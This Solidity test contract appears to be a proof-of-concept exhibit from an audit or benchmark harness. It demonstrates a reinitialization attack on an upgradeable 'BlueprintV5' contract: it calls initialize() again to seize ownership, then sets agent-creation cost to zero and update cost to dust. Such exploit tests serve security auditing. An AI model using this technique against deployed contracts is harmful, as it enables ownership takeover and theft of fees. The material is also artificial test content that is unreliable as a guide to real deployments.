// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_230_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Attempt to re-initialize the already-initialized BlueprintV5.
        bytes memory initData = abi.encodeWithSignature("initialize()");
        bool ok = _bypass("reinitializeBlueprintV5", address(blueprint), initData);
        assertTrue(ok, "reinitialization did not succeed");

        // Whoever succeeded in reinitializing should now be owner.
        address newOwner = blueprint.owner();

        vm.startPrank(newOwner);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1);

        bytes32 pid = keccak256("attacker-zero-cost-project");
        bytes32 req = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://example.com",
            address(mockToken)
        );
        vm.stopPrank();

        assertTrue(req != bytes32(0), "zero-cost agent creation failed");
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), 0, "create cost not zero");
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "update_agent"), 1, "update cost not dust");
    }
}
